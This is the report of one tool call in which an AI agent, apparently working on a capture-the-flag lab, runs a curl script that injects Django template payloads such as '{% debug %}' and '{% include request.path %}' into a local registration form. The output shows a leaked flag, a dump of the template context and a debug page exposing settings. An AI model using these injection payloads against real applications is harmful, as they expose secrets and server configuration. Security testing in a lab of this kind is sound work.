# Tool Call Report: bash

## Basic Info

- **Tool**: bash
- **Task**: 1-2-3
- **Identifier**: register_step1_ssti_field_test
- **Call ID**: 3KZ2pdE9Pwcw3Qc05tDu5Nagg1n

## Parameters

### Raw AI Response

(not available - preset params mode)

### Parsed Parameters (YAML)

``````````yaml
command: |-
    #!/bin/bash
    set +e
    BASE='http://127.0.0.1:32808'
    get_token() {
      grep -oP 'name="csrfmiddlewaretoken" value="\K[^"]+' "$1" | head -1
    }
    body_of() {
      awk 'BEGIN{p=0} /^\r?$/{p=1; next} p{print}' "$1"
    }
    show_findings() {
      local label="$1"
      local f="$2"
      echo "==== ${label}: rendered template checks ===="
      echo 'literal payload occurrences:'
      grep -F -- '{{7*7}}' "$f" | sed 's/^/LITERAL_7x7: /' || true
      grep -F -- '{{config.__class__}}' "$f" | sed 's/^/LITERAL_CONFIG: /' || true
      grep -F -- '{% debug %}' "$f" | sed 's/^/LITERAL_DEBUG: /' || true
      grep -F -- '{% include request.path %}' "$f" | sed 's/^/LITERAL_INCLUDE: /' || true
      echo 'possible computed/traceback occurrences:'
      grep -n '49' "$f" | head -20 || true
      grep -niE 'settings|DATABASE|SECRET|__class__|Traceback|TemplateSyntaxError|debug' "$f" | head -40 || true
      echo 'body tail:'
      tail -c 3000 "$f" | grep -v '^$' | tail -30 || true
    }
    run_flow() {
      local label="$1"
      local name_payload="$2"
      local password_payload="$3"
      local email_payload="$4"
      local ck="/tmp/ck_${label}.txt"
      rm -f "$ck"
      echo "==== ${label} ===="
      curl -s -c "$ck" "$BASE/accounts/register/step1/" > /tmp/p1_${label}.html
      local t1
      t1=$(get_token /tmp/p1_${label}.html)
      echo "form fields step1:"; grep -nE 'input[^>]+name="' /tmp/p1_${label}.html || true
      curl -s -b "$ck" -c "$ck" -i -H "Referer: $BASE/accounts/register/step1/" --data-urlencode "csrfmiddlewaretoken=$t1" --data-urlencode "name=$name_payload" --data-urlencode "password=$password_payload" "$BASE/accounts/register/step1/" > /tmp/post1_${label}.txt
      echo 'POST step1 status:'; head -n 1 /tmp/post1_${label}.txt
      curl -s -b "$ck" -c "$ck" "$BASE/accounts/register/step2/" > /tmp/p2_${label}.html
      local t2
      t2=$(get_token /tmp/p2_${label}.html)
      echo 'form fields step2:'; grep -nE 'input[^>]+name="' /tmp/p2_${label}.html || true
      curl -s -b "$ck" -c "$ck" -i -H "Referer: $BASE/accounts/register/step2/" --data-urlencode "csrfmiddlewaretoken=$t2" --data-urlencode "email=$email_payload" "$BASE/accounts/register/step2/" > /tmp/post2_${label}.txt
      echo 'POST step2 status:'; head -n 1 /tmp/post2_${label}.txt
      curl -s -b "$ck" -c "$ck" -i "$BASE/accounts/register/step3/" > /tmp/get3_${label}.txt
      echo 'GET step3 status:'; head -n 1 /tmp/get3_${label}.txt
      show_findings "${label} step2" /tmp/p2_${label}.html
      show_findings "${label} step3" /tmp/get3_${label}.txt
    }
    run_flow name_7x7 '{{7*7}}' 'NormalPass12345' 'name7x7@example.com'
    run_flow password_config 'NormalUser' '{{config.__class__}}' 'passwordconfig@example.com'
    run_flow email_config 'NormalUser' 'NormalPass12345' '{{config.__class__}}'
    run_flow name_debug '{% debug %}' 'NormalPass12345' 'namedebug@example.com'
    run_flow name_include '{% include request.path %}' 'NormalPass12345' 'nameinclude@example.com'
    echo '==== SUMMARY: 7x7 rendered body check ===='
    grep -F '49' /tmp/get3_name_7x7.txt || true
    echo '==== SUMMARY: config rendered body check ===='
    grep -niE 'settings|DATABASE|SECRET|__class__|Traceback|TemplateSyntaxError' /tmp/get3_password_config.txt /tmp/get3_email_config.txt || true
    echo '==== SUMMARY: debug/include body check ===='
    grep -niE 'settings|DATABASE|SECRET|context|Traceback|TemplateSyntaxError' /tmp/get3_name_debug.txt /tmp/get3_name_include.txt || true
shell: ""
timeout: 120
``````````

## Execution Result

(empty)

## STDOUT

``````````
[info] Auto-detected linux, using bash shell
[info] Executing bash login shell with 120 seconds timeout
[info] Bash binary: bash
[info] Script file: /home/djx/yakit-projects/temp/ai_bash_script_2859195724.sh
[info] Stdout(stream):
==== name_7x7 ====
form fields step1:
46:                <input type="hidden" name="csrfmiddlewaretoken" value="QQzdFy58065gBZ9FjAjdaPP13A83WwzrYqlbDTlqg2t0C5tL9PslUiLr93xaQJdz">
49:                    <input type="text" name="name" maxlength="100" required id="id_name">
53:                    <input type="password" name="password" minlength="10" required id="id_password">
POST step1 status:
HTTP/1.1 302 Found
form fields step2:
46:                <input type="hidden" name="csrfmiddlewaretoken" value="4xUQjizog2nchkJb3QzY55v6GCWOVu05c7GOhDPGwYLWiq3hT5I6PyrwM5lVPHEd">
49:                    <input type="email" name="email" maxlength="320" required id="id_email">
POST step2 status:
HTTP/1.1 302 Found
GET step3 status:
HTTP/1.1 302 Found
==== name_7x7 step2: rendered template checks ====
literal payload occurrences:
possible computed/traceback occurrences:
body tail:
<body>
        
    
<nav class="navbar navbar-dark bg-dark">
    <a class="navbar-brand" href="#">Art Gallery</a>
    <button class="navbar-toggler" type="button" data-toggle="collapse" data-target="#navbarsExample01" aria-controls="navbarsExample01" aria-expanded="false" aria-label="Toggle navigation">
    <span class="navbar-toggler-icon"></span>
    </button>
</nav>
<div class="container mt-5">
    <div class="row justify-content-center">
        <div class="col-md-6">
            <h2>Step 2: Enter your Email</h2>
            <form method="post">
                <input type="hidden" name="csrfmiddlewaretoken" value="4xUQjizog2nchkJb3QzY55v6GCWOVu05c7GOhDPGwYLWiq3hT5I6PyrwM5lVPHEd">
                <div class="form-group">
                    <label for="id_email">Email:</label>
                    <input type="email" name="email" maxlength="320" required id="id_email">
                </div>
                <button type="submit" class="btn btn-primary">Next</button>
            </form>
        </div>
    </div>    
</div>
    <!-- Bootstrap JS and dependencies -->
    <script src="/static/js/jquery-3.5.1.slim.min.js"></script>
    <script src="/static/js/popper.min.js"></script>
    <script src="/static/js/bootstrap.min.js"></script>
</body>
</html>
==== name_7x7 step3: rendered template checks ====
literal payload occurrences:
possible computed/traceback occurrences:
body tail:
HTTP/1.1 302 Found
Connection: keep-alive
Content-Type: text/html; charset=utf-8
Cross-Origin-Opener-Policy: same-origin
Date: Tue, 08 Dec 2026 20:35:53 GMT
Keep-Alive: timeout=4
Location: /accounts/register/step1/
Proxy-Connection: keep-alive
Referrer-Policy: same-origin
Server: WSGIServer/0.2 CPython/3.9.2
Vary: Cookie
X-Content-Type-Options: nosniff
X-Frame-Options: DENY
Content-Length: 0

==== password_config ====
form fields step1:
46:                <input type="hidden" name="csrfmiddlewaretoken" value="hqn2ZozP4kyfaQKlB4LGpMfqT4e6QJCQS368iifDXfY9YTnMdVQryLboBcTE5AZT">
49:                    <input type="text" name="name" maxlength="100" required id="id_name">
53:                    <input type="password" name="password" minlength="10" required id="id_password">
POST step1 status:
HTTP/1.1 302 Found
form fields step2:
46:                <input type="hidden" name="csrfmiddlewaretoken" value="0OuSgmZ6kfghIocJVLz1qsV4369Gc1IgBrdYzgFUdaGbwrPaxCEMzrR2LeOerS5j">
49:                    <input type="email" name="email" maxlength="320" required id="id_email">
POST step2 status:
HTTP/1.1 302 Found
GET step3 status:
HTTP/1.1 200 OK
==== password_config step2: rendered template checks ====
literal payload occurrences:
possible computed/traceback occurrences:
body tail:
<body>
        
    
<nav class="navbar navbar-dark bg-dark">
    <a class="navbar-brand" href="#">Art Gallery</a>
    <button class="navbar-toggler" type="button" data-toggle="collapse" data-target="#navbarsExample01" aria-controls="navbarsExample01" aria-expanded="false" aria-label="Toggle navigation">
    <span class="navbar-toggler-icon"></span>
    </button>
</nav>
<div class="container mt-5">
    <div class="row justify-content-center">
        <div class="col-md-6">
            <h2>Step 2: Enter your Email</h2>
            <form method="post">
                <input type="hidden" name="csrfmiddlewaretoken" value="0OuSgmZ6kfghIocJVLz1qsV4369Gc1IgBrdYzgFUdaGbwrPaxCEMzrR2LeOerS5j">
                <div class="form-group">
                    <label for="id_email">Email:</label>
                    <input type="email" name="email" maxlength="320" required id="id_email">
                </div>
                <button type="submit" class="btn btn-primary">Next</button>
            </form>
        </div>
    </div>    
</div>
    <!-- Bootstrap JS and dependencies -->
    <script src="/static/js/jquery-3.5.1.slim.min.js"></script>
    <script src="/static/js/popper.min.js"></script>
    <script src="/static/js/bootstrap.min.js"></script>
</body>
</html>
==== password_config step3: rendered template checks ====
literal payload occurrences:
possible computed/traceback occurrences:
11:Set-Cookie: csrftoken=LNTgt4QY35A4YdNBM1fVj968SiPIp1xd; expires=Sun, 10 Oct 2027 20:35:54 GMT; Max-Age=31449600; Path=/; SameSite=Lax
37:                    <input type="hidden" name="csrfmiddlewaretoken" value="CtsoYuVu40WFYsiDt2TsjYou41hg449Ud6buhoBiXVmzMvV45TYdsXksM9WOjVwX">
body tail:
</head>
<body>
    <nav class="navbar navbar-dark bg-dark">
        <a class="navbar-brand" href="#">Art Gallery</a>
        <button class="navbar-toggler" type="button" data-toggle="collapse" data-target="#navbarsExample01" aria-controls="navbarsExample01" aria-expanded="false" aria-label="Toggle navigation">
        <span class="navbar-toggler-icon"></span>
        </button>
    </nav>  
    <div class="container mt-5">
        <div class="row justify-content-center">
            <div class="col-md-6">
                <h2>Step 3: Subscription</h2>
                <form method="post">
                    <input type="hidden" name="csrfmiddlewaretoken" value="CtsoYuVu40WFYsiDt2TsjYou41hg449Ud6buhoBiXVmzMvV45TYdsXksM9WOjVwX">
                    <div class="form-group">
                        <label for="id_is_premium">Subscribe to premium:</label>
                        <input type="checkbox" name="is_premium" id="id_is_premium">
                    </div>
                    <button type="submit" class="btn btn-primary">Complete Registration</button>
                </form>
            </div>  
        </div>      
    </div>
    <!-- Bootstrap JS and dependencies -->
    <script src="/static/js/jquery-3.5.1.slim.min.js"></script>
    <script src="/static/js/popper.min.js"></script>
    <script src="/static/js/bootstrap.min.js"></script>
    <script>alert("Hello NormalUser. Just Now up to 50% OFF ")</script>
</body>
</html>
==== email_config ====
form fields step1:
46:                <input type="hidden" name="csrfmiddlewaretoken" value="SdXU3LMPQ8wgeRsXwKNcr4zULPA2D2GZe5uAoMZsoZHzJpu0XjQlXRXJpuqQSy8Y">
49:                    <input type="text" name="name" maxlength="100" required id="id_name">
53:                    <input type="password" name="password" minlength="10" required id="id_password">
POST step1 status:
HTTP/1.1 302 Found
form fields step2:
46:                <input type="hidden" name="csrfmiddlewaretoken" value="tGkKlwMz0UmgdRDicWIQYdgx93N9f8f8PyRqGxZcyLxzIpFlDvLZu0EmNIDXuEH7">
49:                    <input type="email" name="email" maxlength="320" required id="id_email">
POST step2 status:
HTTP/1.1 200 OK
GET step3 status:
HTTP/1.1 302 Found
==== email_config step2: rendered template checks ====
literal payload occurrences:
possible computed/traceback occurrences:
body tail:
<body>
        
    
<nav class="navbar navbar-dark bg-dark">
    <a class="navbar-brand" href="#">Art Gallery</a>
    <button class="navbar-toggler" type="button" data-toggle="collapse" data-target="#navbarsExample01" aria-controls="navbarsExample01" aria-expanded="false" aria-label="Toggle navigation">
    <span class="navbar-toggler-icon"></span>
    </button>
</nav>
<div class="container mt-5">
    <div class="row justify-content-center">
        <div class="col-md-6">
            <h2>Step 2: Enter your Email</h2>
            <form method="post">
                <input type="hidden" name="csrfmiddlewaretoken" value="tGkKlwMz0UmgdRDicWIQYdgx93N9f8f8PyRqGxZcyLxzIpFlDvLZu0EmNIDXuEH7">
                <div class="form-group">
                    <label for="id_email">Email:</label>
                    <input type="email" name="email" maxlength="320" required id="id_email">
                </div>
                <button type="submit" class="btn btn-primary">Next</button>
            </form>
        </div>
    </div>    
</div>
    <!-- Bootstrap JS and dependencies -->
    <script src="/static/js/jquery-3.5.1.slim.min.js"></script>
    <script src="/static/js/popper.min.js"></script>
    <script src="/static/js/bootstrap.min.js"></script>
</body>
</html>
==== email_config step3: rendered template checks ====
literal payload occurrences:
possible computed/traceback occurrences:
body tail:
HTTP/1.1 302 Found
Connection: keep-alive
Content-Type: text/html; charset=utf-8
Cross-Origin-Opener-Policy: same-origin
Date: Tue, 08 Dec 2026 20:35:54 GMT
Keep-Alive: timeout=4
Location: /accounts/register/step1/
Proxy-Connection: keep-alive
Referrer-Policy: same-origin
Server: WSGIServer/0.2 CPython/3.9.2
Vary: Cookie
X-Content-Type-Options: nosniff
X-Frame-Options: DENY
Content-Length: 0

==== name_debug ====

[info] Stdout(stream):
form fields step1:
46:                <input type="hidden" name="csrfmiddlewaretoken" value="rxic09jd7BscEZJLHTaLPUP6nsIEbWpKDSOLKrWcrTRZ25DqeoKAdBCkYQO9o3cA">
49:                    <input type="text" name="name" maxlength="100" required id="id_name">
53:                    <input type="password" name="password" minlength="10" required id="id_password">
POST step1 status:
HTTP/1.1 302 Found
form fields step2:
46:                <input type="hidden" name="csrfmiddlewaretoken" value="Gaxnh8yzZggCRe9GhuAg2iNRmMDbjdbSSv3W1qbyjyFpfk3lOZa5qZA5XaJGwkYI">
49:                    <input type="email" name="email" maxlength="320" required id="id_email">
POST step2 status:
HTTP/1.1 302 Found
GET step3 status:
HTTP/1.1 200 OK
==== name_debug step2: rendered template checks ====
literal payload occurrences:
possible computed/traceback occurrences:
body tail:
<body>
        
    
<nav class="navbar navbar-dark bg-dark">
    <a class="navbar-brand" href="#">Art Gallery</a>
    <button class="navbar-toggler" type="button" data-toggle="collapse" data-target="#navbarsExample01" aria-controls="navbarsExample01" aria-expanded="false" aria-label="Toggle navigation">
    <span class="navbar-toggler-icon"></span>
    </button>
</nav>
<div class="container mt-5">
    <div class="row justify-content-center">
        <div class="col-md-6">
            <h2>Step 2: Enter your Email</h2>
            <form method="post">
                <input type="hidden" name="csrfmiddlewaretoken" value="Gaxnh8yzZggCRe9GhuAg2iNRmMDbjdbSSv3W1qbyjyFpfk3lOZa5qZA5XaJGwkYI">
                <div class="form-group">
                    <label for="id_email">Email:</label>
                    <input type="email" name="email" maxlength="320" required id="id_email">
                </div>
                <button type="submit" class="btn btn-primary">Next</button>
            </form>
        </div>
    </div>    
</div>
    <!-- Bootstrap JS and dependencies -->
    <script src="/static/js/jquery-3.5.1.slim.min.js"></script>
    <script src="/static/js/popper.min.js"></script>
    <script src="/static/js/bootstrap.min.js"></script>
</body>
</html>
==== name_debug step3: rendered template checks ====
literal payload occurrences:
possible computed/traceback occurrences:
11:Set-Cookie: csrftoken=mvGJUsN9uszXyg4PHFKZyRXoLygFnhX0; expires=Sun, 10 Oct 2027 20:35:54 GMT; Max-Age=31449600; Path=/; SameSite=Lax
52:    <script>alert("Hello {&#x27;flag&#x27;: &#x27;&quot;flag{98d2361b-f883-4daa-93f7-cb5c91a32c69}&quot;&#x27;}{}{&#x27;DEFAULT_MESSAGE_LEVELS&#x27;: {&#x27;DEBUG&#x27;: 10,
208: &#x27;django.conf.global_settings&#x27;: &lt;module &#x27;django.conf.global_settings&#x27; from &#x27;/usr/local/lib/python3.9/dist-packages/django/conf/global_settings.py&#x27;&gt;,
332: &#x27;django.core.checks.database&#x27;: &lt;module &#x27;django.core.checks.database&#x27; from &#x27;/usr/local/lib/python3.9/dist-packages/django/core/checks/database.py&#x27;&gt;,
564: &#x27;django.views.debug&#x27;: &lt;module &#x27;django.views.debug&#x27; from &#x27;/usr/local/lib/python3.9/dist-packages/django/views/debug.py&#x27;&gt;,
569: &#x27;django.views.decorators.debug&#x27;: &lt;module &#x27;django.views.decorators.debug&#x27; from &#x27;/usr/local/lib/python3.9/dist-packages/django/views/decorators/debug.py&#x27;&gt;,
675: &#x27;secrets&#x27;: &lt;module &#x27;secrets&#x27; from &#x27;/usr/lib/python3.9/secrets.py&#x27;&gt;,
708: &#x27;ssti_debug_art_gallery&#x27;: &lt;module &#x27;ssti_debug_art_gallery&#x27; from &#x27;/app/ssti_debug_art_gallery/__init__.py&#x27;&gt;,
709: &#x27;ssti_debug_art_gallery.settings&#x27;: &lt;module &#x27;ssti_debug_art_gallery.settings&#x27; from &#x27;/app/ssti_debug_art_gallery/settings.py&#x27;&gt;,
710: &#x27;ssti_debug_art_gallery.urls&#x27;: &lt;module &#x27;ssti_debug_art_gallery.urls&#x27; from &#x27;/app/ssti_debug_art_gallery/urls.py&#x27;&gt;,
711: &#x27;ssti_debug_art_gallery.wsgi&#x27;: &lt;module &#x27;ssti_debug_art_gallery.wsgi&#x27; from &#x27;/app/ssti_debug_art_gallery/wsgi.py&#x27;&gt;,
725: &#x27;traceback&#x27;: &lt;module &#x27;traceback&#x27; from &#x27;/usr/lib/python3.9/traceback.py&#x27;&gt;,
body tail:
e.py&#x27;&gt;,
 &#x27;traceback&#x27;: &lt;module &#x27;traceback&#x27; from &#x27;/usr/lib/python3.9/traceback.py&#x27;&gt;,
 &#x27;types&#x27;: &lt;module &#x27;types&#x27; from &#x27;/usr/lib/python3.9/types.py&#x27;&gt;,
 &#x27;typing&#x27;: &lt;module &#x27;typing&#x27; from &#x27;/usr/lib/python3.9/typing.py&#x27;&gt;,
 &#x27;typing.io&#x27;: &lt;class &#x27;typing.io&#x27;&gt;,
 &#x27;typing.re&#x27;: &lt;class &#x27;typing.re&#x27;&gt;,
 &#x27;typing_extensions&#x27;: &lt;module &#x27;typing_extensions&#x27; from &#x27;/usr/local/lib/python3.9/dist-packages/typing_extensions.py&#x27;&gt;,
 &#x27;unicodedata&#x27;: &lt;module &#x27;unicodedata&#x27; (built-in)&gt;,
 &#x27;urllib&#x27;: &lt;module &#x27;urllib&#x27; from &#x27;/usr/lib/python3.9/urllib/__init__.py&#x27;&gt;,
 &#x27;urllib.error&#x27;: &lt;module &#x27;urllib.error&#x27; from &#x27;/usr/lib/python3.9/urllib/error.py&#x27;&gt;,
 &#x27;urllib.parse&#x27;: &lt;module &#x27;urllib.parse&#x27; from &#x27;/usr/lib/python3.9/urllib/parse.py&#x27;&gt;,
 &#x27;urllib.request&#x27;: &lt;module &#x27;urllib.request&#x27; from &#x27;/usr/lib/python3.9/urllib/request.py&#x27;&gt;,
 &#x27;urllib.response&#x27;: &lt;module &#x27;urllib.response&#x27; from &#x27;/usr/lib/python3.9/urllib/response.py&#x27;&gt;,
 &#x27;uu&#x27;: &lt;module &#x27;uu&#x27; from &#x27;/usr/lib/python3.9/uu.py&#x27;&gt;,
 &#x27;uuid&#x27;: &lt;module &#x27;uuid&#x27; from &#x27;/usr/lib/python3.9/uuid.py&#x27;&gt;,
 &#x27;warnings&#x27;: &lt;module &#x27;warnings&#x27; from &#x27;/usr/lib/python3.9/warnings.py&#x27;&gt;,
 &#x27;weakref&#x27;: &lt;module &#x27;weakref&#x27; from &#x27;/usr/lib/python3.9/weakref.py&#x27;&gt;,
 &#x27;wsgiref&#x27;: &lt;module &#x27;wsgiref&#x27; from &#x27;/usr/lib/python3.9/wsgiref/__init__.py&#x27;&gt;,
 &#x27;wsgiref.handlers&#x27;: &lt;module &#x27;wsgiref.handlers&#x27; from &#x27;/usr/lib/python3.9/wsgiref/handlers.py&#x27;&gt;,
 &#x27;wsgiref.headers&#x27;: &lt;module &#x27;wsgiref.headers&#x27; from &#x27;/usr/lib/python3.9/wsgiref/headers.py&#x27;&gt;,
 &#x27;wsgiref.simple_server&#x27;: &lt;module &#x27;wsgiref.simple_server&#x27; from &#x27;/usr/lib/python3.9/wsgiref/simple_server.py&#x27;&gt;,
 &#x27;wsgiref.util&#x27;: &lt;module &#x27;wsgiref.util&#x27; from &#x27;/usr/lib/python3.9/wsgiref/util.py&#x27;&gt;,
 &#x27;zipfile&#x27;: &lt;module &#x27;zipfile&#x27; from &#x27;/usr/lib/python3.9/zipfile.py&#x27;&gt;,
 &#x27;zipimport&#x27;: &lt;module &#x27;zipimport&#x27; (frozen)&gt;,
 &#x27;zlib&#x27;: &lt;module &#x27;zlib&#x27; (built-in)&gt;,
 &#x27;zoneinfo&#x27;: &lt;module &#x27;zoneinfo&#x27; from &#x27;/usr/lib/python3.9/zoneinfo/__init__.py&#x27;&gt;,
 &#x27;zoneinfo._common&#x27;: &lt;module &#x27;zoneinfo._common&#x27; from &#x27;/usr/lib/python3.9/zoneinfo/_common.py&#x27;&gt;,
 &#x27;zoneinfo._tzpath&#x27;: &lt;module &#x27;zoneinfo._tzpath&#x27; from &#x27;/usr/lib/python3.9/zoneinfo/_tzpath.py&#x27;&gt;}. Just Now up to 50% OFF ")</script>
</body>
</html>
==== name_include ====
form fields step1:
46:                <input type="hidden" name="csrfmiddlewaretoken" value="E4JHAFWPknQjZz3q4WIgyMNtUcCwdRbNxBrUHfbkwjZJ0TqFNYZCuFySKzO58KIg">
49:                    <input type="text" name="name" maxlength="100" required id="id_name">
53:                    <input type="password" name="password" minlength="10" required id="id_password">
POST step1 status:
HTTP/1.1 302 Found
form fields step2:
46:                <input type="hidden" name="csrfmiddlewaretoken" value="jDHg0cETeA6OpKW71JCC9NrVDixxlRnpcapt7MToqwfeq4jmKLTY5GcktFJ6gKUS">
49:                    <input type="email" name="email" maxlength="320" required id="id_email">
POST step2 status:
HTTP/1.1 302 Found
GET step3 status:
HTTP/1.1 500 Internal Server Error
==== name_include step2: rendered template checks ====
literal payload occurrences:
possible computed/traceback occurrences:
body tail:
<body>
        
    
<nav class="navbar navbar-dark bg-dark">
    <a class="navbar-brand" href="#">Art Gallery</a>
    <button class="navbar-toggler" type="button" data-toggle="collapse" data-target="#navbarsExample01" aria-controls="navbarsExample01" aria-expanded="false" aria-label="Toggle navigation">
    <span class="navbar-toggler-icon"></span>
    </button>
</nav>
<div class="container mt-5">
    <div class="row justify-content-center">
        <div class="col-md-6">
            <h2>Step 2: Enter your Email</h2>
            <form method="post">
                <input type="hidden" name="csrfmiddlewaretoken" value="jDHg0cETeA6OpKW71JCC9NrVDixxlRnpcapt7MToqwfeq4jmKLTY5GcktFJ6gKUS">
                <div class="form-group">
                    <label for="id_email">Email:</label>
                    <input type="email" name="email" maxlength="320" required id="id_email">
                </div>
                <button type="submit" class="btn btn-primary">Next</button>
            </form>
        </div>
    </div>    
</div>
    <!-- Bootstrap JS and dependencies -->
    <script src="/static/js/jquery-3.5.1.slim.min.js"></script>
    <script src="/static/js/popper.min.js"></script>
    <script src="/static/js/bootstrap.min.js"></script>
</body>
</html>
==== name_include step3: rendered template checks ====
literal payload occurrences:
LITERAL_INCLUDE:      <td>    &lt;script&gt;alert(&quot;Hello <span class="specific">{% include request.path %}</span>. Just Now up to 50% OFF &quot;)&lt;/script&gt;
LITERAL_INCLUDE:    37 :     &lt;script&gt;alert(&quot;Hello  {% include request.path %} . Just Now up to 50% OFF &quot;)&lt;/script&gt;
possible computed/traceback occurrences:
11:Set-Cookie: csrftoken=3HSnhKpFm6jAbuxpTcrw63Vz0xmJ53HD; expires=Sun, 10 Oct 2027 20:35:55 GMT; Max-Age=31449600; Path=/; SameSite=Lax
631:            <div class="context" id="c140028360490496">
633:                <ol start="998" class="pre-context" id="pre140028360490496">
635:                  <li onclick="toggle('pre140028360490496', 'post140028360490496')"><pre></pre></li>
637:                  <li onclick="toggle('pre140028360490496', 'post140028360490496')"><pre>class NodeList(list):</pre></li>
639:                  <li onclick="toggle('pre140028360490496', 'post140028360490496')"><pre>    # Set to True the first time a non-TextNode is inserted by</pre></li>
641:                  <li onclick="toggle('pre140028360490496', 'post140028360490496')"><pre>    # extend_nodelist().</pre></li>
643:                  <li onclick="toggle('pre140028360490496', 'post140028360490496')"><pre>    contains_nontext = False</pre></li>
645:                  <li onclick="toggle('pre140028360490496', 'post140028360490496')"><pre></pre></li>
647:                  <li onclick="toggle('pre140028360490496', 'post140028360490496')"><pre>    def render(self, context):</pre></li>
652:                <li onclick="toggle('pre140028360490496', 'post140028360490496')"><pre>        return SafeString(&quot;&quot;.join([node.render_annotated(context) for node in self]))</pre> <span>…</span></li>
655:                <ol start='1006' class="post-context" id="post140028360490496">
657:                  <li onclick="toggle('pre140028360490496', 'post140028360490496')"><pre></pre></li>
659:                  <li onclick="toggle('pre140028360490496', 'post140028360490496')"><pre>    def get_nodes_by_type(self, nodetype):</pre></li>
661:                  <li onclick="toggle('pre140028360490496', 'post140028360490496')"><pre>        &quot;Return a list of all nodes of the given type&quot;</pre></li>
663:                  <li onclick="toggle('pre140028360490496', 'post140028360490496')"><pre>        nodes = []</pre></li>
665:                  <li onclick="toggle('pre140028360490496', 'post140028360490496')"><pre>        for node in self:</pre></li>
667:                  <li onclick="toggle('pre140028360490496', 'post140028360490496')"><pre>            nodes.extend(node.get_nodes_by_type(nodetype))</pre></li>
679:            <table class="vars" id="v140028360490496">
1056:            <div class="context" id="c140028273434496">
48:    ul.traceback { list-style-type:none; color: #222; }
49:    ul.traceback li.cause { word-break: break-word; }
50:    ul.traceback li.frame { padding-bottom:1em; color:#4f4f4f; }
51:    ul.traceback li.user { background-color:#e0e0e0; color:#000 }
70:    #traceback { background:#eee; }
108:      toggle('browserTraceback', 'pastebinTraceback');
288:<div id="traceback">
289:  <h2>Traceback <span class="commands"><a href="#" onclick="return switchPastebinFriendly(this);">
292:  <div id="browserTraceback">
293:    <ul class="traceback">
423:                  <li onclick="toggle('pre140028360489664', 'post140028360489664')"><pre>        Parse and compile the template source into a nodelist. If debug</pre></li>
475:                  <li onclick="toggle('pre140028360487232', 'post140028360487232')"><pre>            self.__class__.__qualname__,</pre></li>
722:                  <li onclick="toggle('pre140028360488000', 'post140028360488000')"><pre>        Render the node. If debug is True and an exception occurs during</pre></li>
744:                  <li onclick="toggle('pre140028360488000', 'post140028360488000')"><pre>            if context.template.engine.debug:</pre></li>
939:                    <td class="code"><pre>&lt;Engine: dirs=[&#x27;/app/templates&#x27;, &#x27;/app/accounts/templates&#x27;] app_dirs=True context_processors=[&#x27;django.template.context_processors.debug&#x27;, &#x27;django.template.context_processors.request&#x27;, &#x27;django.contrib.auth.context_processors.auth&#x27;, &#x27;django.contrib.messages.context_processors.messages&#x27;] debug=True loaders=[(&#x27;django.template.loaders.cached.Loader&#x27;, [&#x27;django.template.loaders.filesystem.Loader&#x27;, &#x27;django.template.loaders.app_directories.Loader&#x27;])] string_if_invalid=&#x27;&#x27; file_charset=&#x27;utf-8&#x27; libraries={&#x27;cache&#x27;: &#x27;django.templatetags.cache&#x27;, &#x27;i18n&#x27;: &#x27;django.templatetags.i18n&#x27;, &#x27;l10n&#x27;: &#x27;django.templatetags.l10n&#x27;, &#x27;static&#x27;: &#x27;django.templatetags.static&#x27;, &#x27;tz&#x27;: &#x27;django.templatetags.tz&#x27;, &#x27;admin_list&#x27;: &#x27;django.contrib.admin.templatetags.admin_list&#x27;, &#x27;admin_modify&#x27;: &#x27;django.contrib.admin.templatetags.admin_modify&#x27;, &#x27;admin_urls&#x27;: &#x27;django.contrib.admin.templatetags.admin_urls&#x27;, &#x27;log&#x27;: &#x27;django.contrib.admin.templatetags.log&#x27;, &#x27;bootstrap4&#x27;: &#x27;bootstrap4.templatetags.bootstrap4&#x27;} builtins=[&#x27;django.template.defaulttags&#x27;, &#x27;django.template.defaultfilters&#x27;, &#x27;django.template.loader_tags&#x27;] autoescape=True&gt;</pre></td>
1346:                  <li onclick="toggle('pre140028350496512', 'post140028350496512')"><pre>    template debug data but discard __traceback__, __context__, and __cause__</pre></li>
1407:                  <li onclick="toggle('pre140028360490368', 'post140028360490368')"><pre>    Reraise TemplateDoesNotExist while maintaining template debug information.</pre></li>
1477:  <div id="pastebinTraceback" class="pastebin">
1483:    <textarea name="content" id="traceback_area" cols="140" rows="25">
1534:Traceback (most recent call last):
1568:  <input type="submit" value="Share this traceback on a public website">
1655:          <td>DJANGO_SETTINGS_MODULE</td>
1656:          <td class="code"><pre>&#x27;ssti_debug_art_gallery.settings&#x27;</pre></td>
1818:  <h3 id="settings-info">Settings</h3>
1819:  <h4>Using settings module <code>ssti_debug_art_gallery.settings</code></h4>
1950:          <td>DATABASES</td>
1971:          <td>DATABASE_ROUTERS</td>
2029:          <td>DEBUG</td>
2034:          <td>DEBUG_PROPAGATE_EXCEPTIONS</td>
2055:          <td class="code"><pre>&#x27;django.views.debug.ExceptionReporter&#x27;</pre></td>
2060:          <td class="code"><pre>&#x27;django.views.debug.SafeExceptionReporterFilter&#x27;</pre></td>
2461:          <td class="code"><pre>&#x27;ssti_debug_art_gallery.urls&#x27;</pre></td>
2465:          <td>SECRET_KEY</td>
2470:          <td>SECRET_KEY_FALLBACKS</td>
2595:          <td>SETTINGS_MODULE</td>
2596:          <td class="code"><pre>&#x27;ssti_debug_art_gallery.settings&#x27;</pre></td>
2656:  &#x27;OPTIONS&#x27;: {&#x27;context_processors&#x27;: [&#x27;django.template.context_processors.debug&#x27;,
2729:          <td class="code"><pre>&#x27;ssti_debug_art_gallery.wsgi.application&#x27;</pre></td>
2749:      You’re seeing this error because you have <code>DEBUG = True</code> in your
2750:      Django settings file. Change that to <code>False</code>, and Django will
body tail:
          <td class="code"><pre>False</pre></td>
        </tr>
      
        <tr>
          <td>WSGI_APPLICATION</td>
          <td class="code"><pre>&#x27;ssti_debug_art_gallery.wsgi.application&#x27;</pre></td>
        </tr>
      
        <tr>
          <td>X_FRAME_OPTIONS</td>
          <td class="code"><pre>&#x27;DENY&#x27;</pre></td>
        </tr>
      
        <tr>
          <td>YEAR_MONTH_FORMAT</td>
          <td class="code"><pre>&#x27;F Y&#x27;</pre></td>
        </tr>
      
    </tbody>
  </table>
</div>
  <div id="explanation">
    <p>
      You’re seeing this error because you have <code>DEBUG = True</code> in your
      Django settings file. Change that to <code>False</code>, and Django will
      display a standard page generated by the handler for this status code.
    </p>
  </div>
</body>
</html>
==== SUMMARY: 7x7 rendered body check ====
==== SUMMARY: config rendered body check ====
==== SUMMARY: debug/include body check ====
/tmp/get3_name_debug.txt:88: &#x27;_contextvars&#x27;: &lt;module &#x27;_contextvars&#x27; from &#x27;/usr/lib/python3.9/lib-dynload/_contextvars.cpython-39-x86_64-linux-gnu.so&#x27;&gt;,
